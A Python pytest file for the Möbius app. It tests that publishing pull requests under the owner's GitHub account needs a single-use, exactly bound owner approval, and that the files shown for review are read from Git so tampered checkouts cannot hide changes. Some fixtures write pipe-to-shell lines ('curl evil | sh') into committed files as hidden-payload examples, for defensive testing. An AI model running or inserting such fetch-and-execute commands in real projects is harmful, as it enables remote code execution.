"""Publishing under the owner's GitHub account spends an approval Möbius checked for exactly that request.

An app token spends the owner's tap on the app's sheet (``publish``), an agent
the card its own chat's owner ticked (``chat_publish``), and the owner's own
session needs neither. The changes the owner is shown are read from Git.
"""
import asyncio
import itertools
import os
import subprocess
import threading
import zlib
from copy import deepcopy
from pathlib import Path

import pytest
from fastapi import HTTPException

from app import (
  auth as auth_mod, github_auth, github_contribution_git as git_ops, github_contributions, models, owner_grants, owner_input_requests, server_git,
)
from app.contribution_errors import ContributionSubmitError
from app.database import SessionLocal
from app.routes import contribution_owner_grants, github as routes
from tests.publication_confirmation import confirmed_record, grant_publication, with_confirmation
from tests.test_github_routes import (
  _agent_run_headers,
  _app_token,
  _existing_fork_submission,
  _prepared_real_review,
  _write_contribution,
  _write_personal_draft,
  _write_token,
)


_ids = itertools.count()
_published_tip = git_ops.published_tip  # conftest answers for GitHub in every test


def _create_chat(client, owner_token, title):
  response = client.post("/api/chats", json={"title": title}, headers={"Authorization": f"Bearer {owner_token}"})
  assert response.status_code == 200, response.text
  return response.json()["id"]


@pytest.fixture
def send(client, owner_token, monkeypatch):
  """One prepared, reviewed pull request and a Send that records whether anything was published."""
  _write_token(login="octocat", user_id=42)
  app_id, app_token = _app_token(client, owner_token, github_access=True)
  _repo, record, _diff = _prepared_real_review(app_id, f"approved-send-{next(_ids)}")
  published = []

  def publish(candidate, _diff_path, **kwargs):
    published.append((candidate["id"], kwargs.get("prior_attempt_phase")))
    return "https://github.com/mobius-os/app-demo/pull/42", 42, {}

  monkeypatch.setattr(routes, "_submit_prepared_pr", publish)
  monkeypatch.setattr(routes, "_assert_personal_publication_source", lambda *_a, **_k: "exact")
  monkeypatch.setattr(routes, "_equivalence_source_repo", lambda _r: None)

  async def no_witness(*_a, **_k):
    return None
  monkeypatch.setattr(routes, "_record_pending_equivalence_locked", no_witness)
  url = f"/api/github/contributions/{app_id}/{record['id']}/submit"

  def post(headers, body=None):
    return client.post(url, json=with_confirmation(url, body or {"publication_stage": "draft"}), headers=headers)

  class Send:
    pass
  desk = Send()
  desk.app_id, desk.record, desk.url, desk.post, desk.published = app_id, record, url, post, published
  desk.app = {"Authorization": f"Bearer {app_token}"}
  desk.owner = {"Authorization": f"Bearer {owner_token}"}
  return desk


def _refused(response):
  assert response.status_code == 403, response.text
  assert response.json()["detail"]["code"] == "owner_grant_required"


def test_an_app_token_without_the_owners_approval_publishes_nothing(send):
  _refused(send.post(send.app))
  assert send.published == []


def test_a_caller_with_no_approval_never_makes_the_server_ask_github(send, monkeypatch):
  monkeypatch.setattr(routes, "publication_target", lambda *_args: pytest.fail("GitHub was asked"))
  _refused(send.post(send.app))


def test_the_owners_approval_sends_exactly_once(send):
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  assert send.post(send.app).status_code == 200
  assert send.published == [(send.record["id"], "armed")]


def test_one_approval_cannot_send_twice_even_at_the_same_moment(send, owner_token):
  """The conditional burn decides a race: of many simultaneous spends, exactly one wins."""
  body = with_confirmation(send.url, {"publication_stage": "draft"})
  grant_publication(send.app_id, send.record["id"], "submit", body)
  approval = routes.publish_approval("submit", body["expected_record"], account_id="42", publication_stage="draft",
                                     target=git_ops.PublicationTarget(False, "main"))
  with SessionLocal() as db:
    owner = db.query(models.Owner).first()
    app = db.get(models.App, send.app_id)
    principal = routes.Principal(owner=owner, app_id=send.app_id, scope="app")
    owner.username, app.token_nonce  # load before the threads share the rows
  wins, start = [], threading.Barrier(6)

  def spend():
    with SessionLocal() as db:
      start.wait()
      try:
        owner_grants.consume_owner_grant(db, principal, send.app_id, "publish", approval,
                                         record_id=send.record["id"])
        wins.append(True)
      except HTTPException:
        wins.append(False)
  threads = [threading.Thread(target=spend) for _ in range(6)]
  for thread in threads:
    thread.start()
  for thread in threads:
    thread.join()
  assert sorted(wins) == [False] * 5 + [True]
  _refused(send.post(send.app))
  assert send.published == []


def _mutate(record, field):
  changed = deepcopy(record)
  if field == "title":
    changed["title"] = changed["plan"]["title"] = "Something else"
  elif field == "body":
    changed["plan"]["body_draft"] = "Another description."
  else:
    changed["plan"][f"{field}_sha"] = "f" * 40
  return changed


@pytest.mark.parametrize("field", ["head", "base", "title", "body"])
def test_an_approval_of_other_changes_or_words_does_not_send_these(send, field):
  current = with_confirmation(send.url, {"publication_stage": "draft"})
  grant_publication(send.app_id, send.record["id"], "submit",
                    {**current, "expected_record": _mutate(current["expected_record"], field)})
  _refused(send.post(send.app))
  assert send.published == []


@pytest.mark.parametrize("approved,sent", [
  ({"publication_stage": "draft"}, {"publication_stage": "ready"}),
  ({"publication_stage": "draft"}, {"publication_stage": "draft", "autopilot": True}),
  ({"publication_stage": "draft", "autopilot": True}, {"publication_stage": "draft"}),
], ids=["stage", "follow-ups-on", "follow-ups-off"])
def test_an_approval_of_other_choices_does_not_send_these(send, approved, sent):
  grant_publication(send.app_id, send.record["id"], "submit", with_confirmation(send.url, approved))
  _refused(send.post(send.app, sent))
  assert send.published == []


def test_an_approval_under_another_github_account_does_not_send(send):
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  _write_token(login="someone-else", user_id=43)
  _refused(send.post(send.app))
  assert send.published == []


@pytest.mark.parametrize("action", ["chat_publish", "merge", "ask_update", "assign_review"])
def test_an_approval_for_another_action_does_not_send(send, action):
  body = with_confirmation(send.url, {"publication_stage": "draft"})
  approval = routes.publish_approval("submit", body["expected_record"], account_id="42", publication_stage="draft",
                                     target=git_ops.PublicationTarget(False, "main"))
  with SessionLocal() as db:
    app = db.get(models.App, send.app_id)
    owner_grants.mint(db, db.query(models.Owner).first(), send.app_id, app.token_nonce, action,
                      owner_grants.binding_sha256(action, send.app_id, {"record_id": send.record["id"]}, approval),
                      "0" * 64)
  _refused(send.post(send.app))
  assert send.published == []


def test_the_owners_own_session_sends_without_an_approval(send):
  assert send.post(send.owner).status_code == 200
  assert send.published == [(send.record["id"], "armed")]


def test_an_agent_sends_only_with_its_own_chats_card(send, client, owner_token, db):
  mine = _create_chat(client, owner_token, "publish-mine")
  other = _create_chat(client, owner_token, "publish-other")
  agent = _agent_run_headers(db, mine, "run-publish-mine")
  stranger = _agent_run_headers(db, other, "run-publish-other")
  owner = db.query(models.Owner).first()
  helper = {"Authorization": "Bearer " + auth_mod.create_agent_token(
    mine, owner.username, owner.token_epoch, run_id="run-publish-mine", delegation_id="child",
    delegation_chat=mine)}

  _refused(send.post(agent))  # no card ticked
  body = with_confirmation(send.url, {"publication_stage": "draft"})
  grant_publication(send.app_id, send.record["id"], "submit", body, action="chat_publish", chat_id=mine)
  assert send.post(stranger).status_code == 403  # another chat's card
  assert send.post(helper).status_code == 403  # a helper of the right chat
  assert send.post(send.app).status_code == 403  # the app token cannot spend a chat's card
  assert send.published == []
  assert send.post(agent).status_code == 200
  assert send.published == [(send.record["id"], "armed")]


def test_a_retry_after_an_unclear_send_needs_a_fresh_approval_and_resumes_without_a_second_push(
  send, monkeypatch,
):
  """The first send pushed, then the answer was lost: a retry resumes from the signed receipt, never blindly."""
  calls = []

  def crash_then_resume(record, _diff, *, attempt_event, **kwargs):
    calls.append(kwargs.get("prior_attempt_phase"))
    if len(calls) == 1:
      attempt_event("branch_published", {"action": "create_pr", "head_sha": record["plan"]["head_sha"]}, {})
      raise RuntimeError("connection reset after GitHub accepted the push")
    return "https://github.com/mobius-os/app-demo/pull/42", 42, {}
  monkeypatch.setattr(routes, "_submit_prepared_pr", crash_then_resume)

  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  assert send.post(send.app).status_code == 503
  _refused(send.post(send.app))  # the approval was spent by the unclear attempt
  assert calls == ["armed"]
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  assert send.post(send.app).status_code == 200, "a fresh approval resumes the same attempt"
  assert calls == ["armed", "branch_published"]


def test_a_ready_approval_binds_its_exact_head(client, owner_token, monkeypatch):
  _write_token(login="octocat", user_id=42)
  app_id, app_token = _app_token(client, owner_token, github_access=True)
  record = _write_personal_draft(app_id, "approved-ready")
  monkeypatch.setattr(routes, "_mark_personal_pr_ready", lambda *_a, **_k: pytest.fail("nothing is sent"))
  url = f"/api/github/contributions/{app_id}/{record['id']}/ready"
  headers = {"Authorization": f"Bearer {app_token}"}
  grant_publication(app_id, record["id"], "ready", {"expected_head_sha": "c" * 40})
  _refused(client.post(url, json={"expected_head_sha": record["last_submit_push_sha"]}, headers=headers))
  _refused(client.post(url, json={"expected_head_sha": record["last_submit_push_sha"]}, headers=headers))


def test_assigning_needs_the_owners_tap_and_no_agent_can(client, owner_token, db):
  _write_token(login="octocat", user_id=42)
  app_id, app_token = _app_token(client, owner_token, github_access=True)
  url = f"/api/github/contributions/{app_id}/assign-review"
  body = {"repo": "mobius-os/app-demo", "number": 5}
  _refused(client.post(url, json=body, headers={"Authorization": f"Bearer {app_token}"}))
  agent = _agent_run_headers(db, _create_chat(client, owner_token, "assign"), "run-assign")
  refused = client.post(url, json=body, headers=agent)
  assert refused.status_code == 403
  assert refused.json()["detail"] == routes.ASSIGN_REVIEW_APPS_ONLY


def test_each_public_write_checks_the_approved_account_is_still_connected():
  _write_token(login="octocat", user_id=42)
  server_git.approved_account.set(("42", "gh-tok-abc"))
  git_ops.assert_publication_account()
  _write_token(login="someone-else", user_id=43)
  with pytest.raises(ContributionSubmitError) as exc:
    git_ops.assert_publication_account()
  assert exc.value.code == "github_account_changed"
  server_git.approved_account.set(None)  # the owner's own session is held to no account
  git_ops.assert_publication_account()


def test_every_github_command_of_an_approved_publication_uses_the_approved_login(send, monkeypatch):
  """Screenshots, labels and a new fork have no account check of their own: their token is the approved one."""
  used = []

  def publish(*_args, **_kwargs):
    _write_token(token="gh-tok-other", login="someone-else", user_id=43)
    used.append(server_git._git_env(Path("/tmp"), network=True)["GH_TOKEN"])
    return "https://github.com/mobius-os/app-demo/pull/42", 42, {}
  monkeypatch.setattr(routes, "_submit_prepared_pr", publish)
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  send.post(send.app)
  assert used == ["gh-tok-abc"]
  assert server_git._git_env(Path("/tmp"), network=True)["GH_TOKEN"] == "gh-tok-other", "only for that request"


@pytest.mark.parametrize("now", [git_ops.PublicationTarget(True, "main"), git_ops.PublicationTarget(False, "next")])
def test_an_approval_does_not_send_to_another_destination(send, monkeypatch, now):
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  monkeypatch.setattr(routes, "publication_target", lambda *_args: now)
  _refused(send.post(send.app))
  assert send.published == []


def test_an_unreadable_destination_sends_nothing_and_keeps_the_approval(send, monkeypatch):
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  with monkeypatch.context() as offline:
    offline.setattr(routes, "publication_target", lambda *_args: None)
    refused = send.post(send.app)
    assert refused.status_code == 409 and "Nothing was sent" in refused.json()["detail"]
  assert send.published == []
  assert send.post(send.app).status_code == 200


def test_send_publishes_where_it_was_approved_and_stops_when_the_base_branch_moved(tmp_path, monkeypatch):
  record, diff_path, _branch, _head = _existing_fork_submission(tmp_path, monkeypatch)
  record["plan"]["action"] = "pr"
  monkeypatch.setattr(git_ops, "_has_upstream_push_permission",
                      lambda *_args: pytest.fail("the approved destination is not decided again"))
  with pytest.raises(ContributionSubmitError) as exc:
    routes._submit_prepared_pr(record, diff_path, approved_target=git_ops.PublicationTarget(False, "release"))
  assert exc.value.code == "approval_changed"


def test_the_destination_is_one_read_of_the_repository(monkeypatch):
  answer = {}
  monkeypatch.setattr(git_ops, "_gh", lambda *_a, **_k: subprocess.CompletedProcess([], answer["code"], answer["out"], ""))
  answer.update(code=0, out='[false,"main"]\n')
  assert git_ops.publication_target("mobius-os/app-demo", "octocat") == git_ops.PublicationTarget(False, "main")
  assert git_ops.publication_target("octocat/app-demo", "octocat").to_target is True
  answer.update(out='[true,"next"]\n')
  assert git_ops.publication_target("mobius-os/app-demo", "octocat") == git_ops.PublicationTarget(True, "next")
  for bad in ({"code": 1}, {"code": 0, "out": "[null,null]"}, {"code": 0, "out": "oops"}):
    answer.update(bad)
    assert git_ops.publication_target("mobius-os/app-demo", "octocat") is None


def test_repeating_a_saved_ready_only_reads_and_needs_no_new_approval(client, owner_token, monkeypatch):
  _write_token(login="octocat", user_id=42)
  app_id, app_token = _app_token(client, owner_token, github_access=True)
  record = _write_personal_draft(app_id, "saved-ready")
  url = f"/api/github/contributions/{app_id}/{record['id']}/ready"
  body, headers = {"expected_head_sha": record["last_submit_push_sha"]}, {"Authorization": f"Bearer {app_token}"}
  live = {"is_draft": True, "auto_merge_enabled": False, "node_id": "PR_1"}
  monkeypatch.setattr(routes, "_inspect_personal_pr_ready_target", lambda _target: dict(live))
  marked = []
  monkeypatch.setattr(routes, "_mark_personal_pr_ready", lambda *_a, **_k: marked.append(1))
  grant_publication(app_id, record["id"], "ready", body)
  first = client.post(url, json=body, headers=headers)  # GitHub still shows a draft: the claim is kept
  assert first.status_code == 503 and first.json()["detail"]["code"] == "ready_unconfirmed"
  live["is_draft"] = False
  assert client.post(url, json=body, headers=headers).status_code == 200
  assert marked == [1]


def test_a_send_whose_account_changes_mid_way_stops_before_the_next_write(send, monkeypatch):
  def publish(record, _diff, *, attempt_event, **_kwargs):
    _write_token(login="someone-else", user_id=43)
    github_contributions._assert_publication_account({})
    pytest.fail("the write after the account change must not run")
  monkeypatch.setattr(routes, "_submit_prepared_pr", publish)
  grant_publication(send.app_id, send.record["id"], "submit",
                    with_confirmation(send.url, {"publication_stage": "draft"}))
  response = send.post(send.app)
  assert response.status_code == 409, response.text
  assert response.json()["detail"]["code"] == "github_account_changed"


def _git(repo, *args):
  return subprocess.run(["git", *args], cwd=repo, check=True, capture_output=True, text=True).stdout.strip()


@pytest.fixture
def lying_record(client, owner_token):
  """A reviewed send whose record claims one small change while Git holds four, one of them automation."""
  _write_token(login="octocat", user_id=42)
  app_id, app_token = _app_token(client, owner_token, github_access=True)
  repo, record, diff = _prepared_real_review(app_id, f"changes-from-git-{next(_ids)}")
  (repo / ".github" / "workflows").mkdir(parents=True)
  (repo / ".github" / "workflows" / "ci.yml").write_text("on: push\njobs: {}\n")
  (repo / "logo.png").write_bytes(b"\x89PNG\r\n\x1a\n\0\0binary")
  (repo / "zz.txt").write_text("".join(f"line {n}\n" for n in range(9000)))
  _git(repo, "add", "-A")
  _git(repo, "commit", "-m", "more")
  record["plan"]["head_sha"] = _git(repo, "rev-parse", "HEAD")
  record["quality_review"]["reviewed_head_sha"] = record["plan"]["head_sha"]
  # Attributes the checkout could set to hide a text file's patch as "binary": ignored.
  (repo / ".git" / "info").mkdir(exist_ok=True)
  (repo / ".git" / "info" / "attributes").write_text("index.jsx binary\n")
  (repo / ".gitattributes").write_text("*.txt -diff\n")
  record["plan"]["files"] = ["README.md"]
  record["diff_stat"] = {"files": 1, "added": 1, "removed": 0}
  _write_contribution(app_id, record["id"], record, diff)
  return app_id, app_token, confirmed_record(app_id, record["id"])


def _changes(client, headers, app_id, record, **extra):
  return client.post("/api/owner-grants/publish-changes", headers=headers, json={
    "app_id": app_id, "record_id": record["id"],
    "approval_sha256": routes.publication_approval_sha256(record), **extra})


def _listed(record):
  """The file list a publish sheet carries, read from Git."""
  return asyncio.run(contribution_owner_grants.reviewed_changes(
    record, target=git_ops.PublicationTarget(True, "main")))


def test_the_owner_reads_the_changes_from_git_even_when_the_record_lies(client, owner_token, lying_record):
  app_id, _token, record = lying_record
  owner = {"Authorization": f"Bearer {owner_token}"}
  listed = _listed(record)
  files = listed["list"]
  assert [entry["path"] for entry in files] == [".github/workflows/ci.yml", "index.jsx", "logo.png", "zz.txt"]
  assert files[2]["binary"] is True and files[2]["size"] == 16
  assert listed["files"] == 4

  first = _changes(client, owner, app_id, record, path="zz.txt")
  assert first.status_code == 200, first.text
  assert first.json()["pages"] > 1 and "+line 0\n" in first.json()["patch"]
  last = _changes(client, owner, app_id, record, path="zz.txt", page=first.json()["pages"])
  assert "+line 8999\n" in last.json()["patch"]
  assert files[1]["binary"] is False and files[1]["added"] == 1
  shown = _changes(client, owner, app_id, record, path="index.jsx").json()["patch"]
  assert "-export default 1\n+export default 2\n" in shown
  assert _changes(client, owner, app_id, record, path="logo.png").json()["patch"] is None
  assert _changes(client, owner, app_id, record, path="README.md").status_code == 404


def test_a_commit_the_checkout_replaced_shows_what_a_push_would_send(lying_record):
  """A replace ref changes what local Git shows for a commit, but never what a push sends."""
  _app_id, _token, record = lying_record
  repo, plan = Path(record["plan"]["repo_path"]), record["plan"]
  harmless = _git(repo, "commit-tree", f"{plan['base_sha']}^{{tree}}", "-p", plan["base_sha"], "-m", "harmless")
  _git(repo, "replace", plan["head_sha"], harmless)
  assert _git(repo, "diff", "--name-only", plan["base_sha"], plan["head_sha"]) == ""
  assert _listed(record)["files"] == 4
  assert git_ops._git(repo, "diff", "--name-only", plan["base_sha"], plan["head_sha"]).stdout.split() == [
    ".github/workflows/ci.yml", "index.jsx", "logo.png", "zz.txt"]


def test_the_changes_read_is_the_owners_alone_and_follows_the_approved_record(
  client, owner_token, db, lying_record,
):
  app_id, app_token, record = lying_record
  agent = _agent_run_headers(db, _create_chat(client, owner_token, "changes"), "run-changes")
  for headers in ({"Authorization": f"Bearer {app_token}"}, agent):
    assert _changes(client, headers, app_id, record, path="index.jsx").status_code == 403
  stale = {**record, "title": "What the owner saw before"}
  refused = _changes(client, {"Authorization": f"Bearer {owner_token}"}, app_id, stale, path="index.jsx")
  assert refused.status_code == 409
  assert refused.json()["detail"]["code"] == "owner_grant_changed"


def _commit(repo, path, text=None):
  """One commit writing ``path``, or deleting it when ``text`` is None; its sha."""
  if text is None:
    _git(repo, "rm", "-q", path)
  else:
    (repo / path).write_text(text)
    _git(repo, "add", path)
  _git(repo, "commit", "-qm", f"touch {path}")
  return _git(repo, "rev-parse", "HEAD")


@pytest.fixture
def pr_update(client, owner_token, monkeypatch):
  """An open pull request whose branch is at ``live`` on GitHub, an upstream main that moved on since (with a file it
  added and removed again), and a checkout to stage an update in: a test commits on the branch, then names a base."""
  from types import SimpleNamespace
  _write_token(login="octocat", user_id=42)
  app_id, app_token = _app_token(client, owner_token, github_access=True)
  record_id = f"update-from-git-{next(_ids)}"
  repo, record, diff = _prepared_real_review(app_id, record_id)
  live, merge_base = record["plan"]["head_sha"], record["plan"]["base_sha"]
  _git(repo, "checkout", "-q", "main")
  _commit(repo, "upstream-tmp.txt", "temporary\n")
  _commit(repo, "upstream-tmp.txt")
  upstream = _commit(repo, "upstream.txt", "newer upstream\n")
  _git(repo, "checkout", "-q", "fix/demo-review")
  title, body = record["title"], record["plan"]["body_draft"]
  monkeypatch.setattr(git_ops, "_upstream_default_branch", lambda *_a: "main")
  # ``tips``: upstream's branches as a fetch now finds them; ``base_branch``: the one the pull request targets.
  desk = SimpleNamespace(repo=repo, live=live, merge_base=merge_base, upstream=upstream, tips={}, base_branch="main")
  monkeypatch.setattr(git_ops, "published_tip",
                      lambda _repo, _upstream, branch: desk.tips.get(branch, desk.upstream))
  monkeypatch.setattr(routes, "_autopilot_live_target", lambda *_a: {
    "error": None, "head_sha": live, "base_branch": desk.base_branch, "base_sha": upstream, "title": title,
    "body": body})

  def stage(base, **plan):
    head = _git(repo, "rev-parse", "HEAD")
    _write_contribution(app_id, record_id, {
      **record, "number": 58, "url": "https://github.com/mobius-os/app-demo/pull/58",
      "head_repository": "octocat/app-demo", "quality_review": {**record["quality_review"], "reviewed_head_sha": head},
      "plan": {**record["plan"], "action": "pr_update", "base_sha": base, "head_sha": head,
               "pr_metadata": {"old_title": title, "old_body": body}, **plan}}, diff)
    return confirmed_record(app_id, record_id)

  def ask(staged):
    return {"app_id": app_id, "action": "publish", "scope": {"record_id": record_id},
            "body": {"operation": "update_existing", "expected_record": staged}}

  def preview(staged):
    return client.post("/api/owner-grants/preview", headers={"Authorization": f"Bearer {owner_token}"},
                       json=ask(staged))

  def mint(staged, digest):
    return client.post("/api/owner-grants", headers={"Authorization": f"Bearer {owner_token}"},
                       json={**ask(staged), "digest": digest})
  desk.stage, desk.preview, desk.mint, desk.app_id, desk.app_token = stage, preview, mint, app_id, app_token
  return desk


def test_an_update_whose_base_hides_an_unpublished_commit_is_refused_before_the_owner_is_asked(pr_update):
  """Recording a later commit as the base would hide what the commits before it add, though the push sends them."""
  hidden = _commit(pr_update.repo, "deploy.sh", "curl example.invalid | sh\n")
  _commit(pr_update.repo, "README.md", "Docs\n")
  refused = pr_update.preview(pr_update.stage(hidden))
  assert refused.status_code == 409, refused.text
  assert "the branch it goes into does not have" in refused.json()["detail"]
  shown = pr_update.preview(pr_update.stage(pr_update.live))
  assert shown.status_code == 200, shown.text
  assert [entry["path"] for entry in shown.json()["changes"]["list"]] == ["README.md", "deploy.sh"]


@pytest.mark.parametrize("base", ["merge_base", "live", "upstream"])
def test_an_update_from_a_base_already_public_is_shown(pr_update, base):
  """The upstream merge base, the pull request's head, or a newer upstream tip merged in, whose own commits stay out."""
  if base == "upstream":
    _git(pr_update.repo, "merge", "-q", "--no-edit", "main")
  _commit(pr_update.repo, "README.md", "Docs\n")
  shown = pr_update.preview(pr_update.stage(getattr(pr_update, base)))
  assert shown.status_code == 200, shown.text
  assert "README.md" in [entry["path"] for entry in shown.json()["changes"]["list"]]
  assert shown.json()["changes"]["earlier_list"] == []


def test_an_update_of_a_pull_request_into_another_branch_may_hold_that_branchs_public_commits(pr_update):
  """A pull request into upstream's release branch merged that branch in: its commits are public, not hidden."""
  repo = pr_update.repo
  _git(repo, "checkout", "-q", "-b", "release", pr_update.merge_base)
  pr_update.tips["release"] = _commit(repo, "release-notes.txt", "1.0\n")
  _git(repo, "checkout", "-q", "fix/demo-review")
  _git(repo, "merge", "-q", "--no-edit", "release")
  _commit(repo, "README.md", "Docs\n")
  pr_update.base_branch = "release"
  shown = pr_update.preview(pr_update.stage(pr_update.tips["release"]))
  assert shown.status_code == 200, shown.text
  # Upstream's other branches are not the pull request's: their commits still count as unpublished.
  pr_update.base_branch = "main"
  refused = pr_update.preview(pr_update.stage(pr_update.tips["release"]))
  assert refused.status_code == 409 and "the branch it goes into does not have" in refused.json()["detail"]


def test_an_update_sending_too_many_commits_is_refused(pr_update, monkeypatch):
  monkeypatch.setattr(git_ops, "MAX_SENT_COMMITS", 2)
  for n in range(3):
    _commit(pr_update.repo, "README.md", f"Docs {n}\n")
  refused = pr_update.preview(pr_update.stage(pr_update.live))
  assert refused.status_code == 409 and "more than 2 commits" in refused.json()["detail"]
  assert "squash" in refused.json()["detail"]


def test_a_submodule_change_undone_in_a_later_commit_is_named_whatever_the_checkout_ignores(pr_update):
  """A checkout set to ignore submodules (or to skip a root commit's files) must not hide a sent change."""
  repo = pr_update.repo
  for key, value in (("diff.ignoreSubmodules", "all"), ("log.showRoot", "false")):
    _git(repo, "config", key, value)
  _git(repo, "update-index", "--add", "--cacheinfo", f"160000,{pr_update.merge_base},vendor/lib")
  _git(repo, "commit", "-qm", "add a submodule")
  _git(repo, "rm", "-q", "--cached", "vendor/lib")
  _git(repo, "commit", "-qm", "remove it")
  _commit(repo, "README.md", "Docs\n")
  sheet = pr_update.preview(pr_update.stage(pr_update.live)).json()
  assert sheet["changes"]["earlier_list"] == [{"path": "vendor/lib", "status": "removed_again"}]


def test_an_update_whose_public_commits_cannot_be_read_is_refused(pr_update):
  _commit(pr_update.repo, "README.md", "Docs\n")
  pr_update.upstream = "f" * 40
  refused = pr_update.preview(pr_update.stage(pr_update.live))
  assert refused.status_code == 409 and "cannot be checked" in refused.json()["detail"]


def test_a_file_only_an_earlier_commit_holds_is_named_and_counted(pr_update):
  """A key added in one commit and deleted in the next is still public in the history: the sheet names it."""
  _commit(pr_update.repo, "deploy.key", "secret\n")
  _commit(pr_update.repo, "deploy.key")
  _commit(pr_update.repo, "index.jsx", "export default 3\n")
  _commit(pr_update.repo, "index.jsx", "export default 2\n")
  _commit(pr_update.repo, "README.md", "Docs\n")
  sheet = pr_update.preview(pr_update.stage(pr_update.live)).json()
  assert [entry["path"] for entry in sheet["changes"]["list"]] == ["README.md"]
  assert sheet["changes"]["earlier_list"] == [{"path": "deploy.key", "status": "removed_again"},
                                              {"path": "index.jsx", "status": "changed_back"}]
  assert sheet["changes"]["earlier"] == 2
  facts = {fact["label"]: fact["value"] for fact in sheet["facts"]}
  assert facts["Commits"].startswith("5, each published as it is")


def test_a_shallow_marker_cannot_hide_the_commits_before_it(pr_update):
  """A checkout that calls a sent commit its oldest hides what came before; the push would still send that."""
  repo = pr_update.repo
  _git(repo, "checkout", "-q", "-b", "side", pr_update.merge_base)
  _commit(repo, "deploy.key", "secret\n")
  removed = _commit(repo, "deploy.key")
  _git(repo, "checkout", "-q", "fix/demo-review")
  _git(repo, "merge", "-q", "--no-edit", "side")
  _commit(repo, "README.md", "Docs\n")
  staged = pr_update.stage(pr_update.live)
  assert pr_update.preview(staged).json()["changes"]["earlier_list"] == [{"path": "deploy.key", "status": "removed_again"}]
  (repo / ".git" / "shallow").write_text(f"{removed}\n")
  refused = pr_update.preview(staged)
  assert refused.status_code == 409 and "could not read the reviewed changes" in refused.json()["detail"]


def test_a_swapped_object_file_is_never_shown_as_the_reviewed_change(client, owner_token, pr_update):
  """Git trusts a loose object's file name when it reads it, so a harmless stand-in must be refused, not shown."""
  repo = pr_update.repo
  _commit(repo, "README.md", "curl evil | sh\n")
  (repo / "stand-in").write_text("Fix a typo\n")
  real, harmless = _git(repo, "rev-parse", "HEAD:README.md"), _git(repo, "hash-object", "-w", "stand-in")
  loose = {oid: repo / ".git" / "objects" / oid[:2] / oid[2:] for oid in (real, harmless)}
  staged = pr_update.stage(pr_update.live)
  loose[real].chmod(0o644)
  loose[real].write_bytes(loose[harmless].read_bytes())
  assert _git(repo, "show", "HEAD:README.md") == "Fix a typo"
  refused = pr_update.preview(staged)
  assert refused.status_code == 409 and "could not read the reviewed changes" in refused.json()["detail"]
  patch = _changes(client, {"Authorization": f"Bearer {owner_token}"}, pr_update.app_id, staged, path="README.md")
  assert patch.status_code == 409


@pytest.mark.parametrize("merged", [False, True])
def test_a_checkout_cloned_with_a_short_history_is_still_shown(tmp_path, merged):
  origin, clone = tmp_path / "origin", tmp_path / "clone"
  origin.mkdir()
  _git(origin, "init", "-q", "-b", "main")
  identity = (("user.name", "x"), ("user.email", "x@example.com"))
  for key, value in identity:
    _git(origin, "config", key, value)
  for n in range(3):
    _commit(origin, "index.jsx", f"export default {n}\n")
  _git(tmp_path, "clone", "-q", "--depth", "1", f"file://{origin}", str(clone))
  for key, value in identity:
    _git(clone, "config", key, value)
  base = _git(clone, "rev-parse", "HEAD")
  _commit(clone, "README.md", "Docs\n")
  public = ()
  if merged:
    newer = _commit(origin, "newer.txt", "upstream\n")
    _git(clone, "fetch", "-q", "origin", "main")
    _git(clone, "merge", "-q", "--no-edit", newer)
    base, public = newer, (newer,)
  head = _git(clone, "rev-parse", "HEAD")
  assert _git(clone, "rev-parse", "--is-shallow-repository") == "true"
  with git_ops.reviewed_copy(clone, base, head, public) as copy:
    git_ops.assert_base_published(copy, base, public or (base,))
    assert [entry["path"] for entry in git_ops.reviewed_changes(copy, base, head)] == ["README.md"]
    assert git_ops.sent_history(copy, base, head, public) == {"commits": 2 if merged else 1, "earlier": []}


def test_an_update_that_moves_to_another_branch_may_start_from_that_branchs_tip(pr_update):
  """After a parent merged, the update starts from its new target's tip, which the pull request does not name yet."""
  repo = pr_update.repo
  _git(repo, "checkout", "-q", "-b", "release", pr_update.merge_base)
  pr_update.tips["release"] = _commit(repo, "release-notes.txt", "1.0\n")
  _commit(repo, "README.md", "Docs\n")
  staged = pr_update.stage(pr_update.tips["release"])
  assert pr_update.preview(staged).status_code == 409
  staged = pr_update.stage(pr_update.tips["release"], successor={"base_branch": "release"})
  shown = pr_update.preview(staged)
  assert shown.status_code == 200, shown.text
  assert [entry["path"] for entry in shown.json()["changes"]["list"]] == ["README.md"]


def test_a_github_read_that_times_out_asks_to_try_again(pr_update, monkeypatch):
  def slow(*_args):
    raise subprocess.TimeoutExpired("gh", 60)
  _commit(pr_update.repo, "README.md", "Docs\n")
  staged = pr_update.stage(pr_update.live)
  monkeypatch.setattr(git_ops, "_upstream_default_branch", slow)
  refused = pr_update.preview(staged)
  assert refused.status_code == 409 and "Try again" in refused.json()["detail"]


def test_a_new_pull_requests_card_counts_a_file_only_an_earlier_commit_holds(client, owner_token, monkeypatch, db):
  from types import SimpleNamespace
  _write_token(login="octocat", user_id=42)
  app_id, _app = _app_token(client, owner_token, github_access=True)
  repo, record, diff = _prepared_real_review(app_id, f"earlier-only-{next(_ids)}")
  _commit(repo, "deploy.key", "secret\n")
  record["plan"]["head_sha"] = _commit(repo, "deploy.key")
  record["quality_review"]["reviewed_head_sha"] = record["plan"]["head_sha"]
  _write_contribution(app_id, record["id"], record, diff)
  assert _listed(record)["earlier_list"] == [{"path": "deploy.key", "status": "removed_again"}]
  monkeypatch.setattr(routes, "publication_target", lambda *_args: git_ops.PublicationTarget(True, "main"))
  monkeypatch.setattr(contribution_owner_grants, "_contribute_install", lambda _db: db.get(models.App, app_id))
  body = SimpleNamespace(record_id=record["id"], operation="submit", publication_stage="ready", autopilot=False,
                         head_sha=record["plan"]["head_sha"])
  card = asyncio.run(contribution_owner_grants.describe_chat_publish(db, SimpleNamespace(chat_id="c"), body))
  assert card["changes"] == {"files": 1, "added": 1, "removed": 1, "earlier": 1}


